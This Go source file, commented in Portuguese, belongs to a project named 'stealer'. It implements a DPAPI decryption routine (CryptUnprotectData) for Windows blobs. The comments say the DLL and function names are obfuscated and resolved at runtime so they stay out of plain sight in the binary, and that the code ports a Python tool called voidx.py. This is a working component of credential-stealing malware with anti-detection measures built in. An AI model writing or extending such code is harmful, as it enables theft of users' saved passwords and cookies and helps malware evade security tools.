//go:build windows

package crypto

import (
	"errors"
	"syscall"
	"unsafe"

	"stealer/internal/obf"
)

// dataBlob espelha o DATA_BLOB do Windows ({DWORD cbData; BYTE *pbData}) usado
// na entrada e na saída do CryptUnprotectData.
type dataBlob struct {
	Size uint32
	Data *byte
}

// As APIs são resolvidas em runtime, com os nomes ofuscados pelo pacote obf, para
// não deixar os nomes reais de DLL/função em claro no binário. Os identificadores
// são neutros de propósito (nomes de símbolo ficam nos metadados do binário).
var (
	dpapiDLL      = syscall.NewLazyDLL(obf.DllDpapi)
	procUnprotect = dpapiDLL.NewProc(obf.ApiDpapiUnprotect)
	procFreeBlob  = syscall.NewLazyDLL("kernel32.dll").NewProc(obf.ApiFreeBlob)
)

// Unprotect decifra um blob DPAPI.
// Espelha CryptUnprotectData do voidx.py: entropy vazia e flags 0x01
// (CRYPTPROTECT_UI_FORBIDDEN). A saída é copiada para memória do Go antes de
// liberar o buffer com LocalFree.
func Unprotect(blob []byte) ([]byte, error) {
	if len(blob) == 0 {
		return nil, errors.New("dpapi: blob vazio")
	}

	in := dataBlob{Size: uint32(len(blob)), Data: &blob[0]}
	var out dataBlob
	// entropy == nil replica o `entropy=b''` do Python (blob de tamanho 0).
	// CryptUnprotectData retorna BOOL: r1 == 0 indica falha (err carrega a causa).
	r1, _, err := procUnprotect.Call(
		uintptr(unsafe.Pointer(&in)), // pDataIn
		0,                            // ppszDataDescr
		0,                            // pOptionalEntropy
		0,                            // pvReserved
		0,                            // pPromptStruct
		0x01,                         // dwFlags: CRYPTPROTECT_UI_FORBIDDEN
		uintptr(unsafe.Pointer(&out)), // pDataOut
	)
	if r1 == 0 {
		return nil, err
	}
	defer procFreeBlob.Call(uintptr(unsafe.Pointer(out.Data)))

	if out.Data == nil || out.Size == 0 {
		return nil, errors.New("dpapi: saída vazia")
	}
	res := unsafe.Slice(out.Data, out.Size)
	cp := make([]byte, len(res))
	copy(cp, res)
	return cp, nil
}
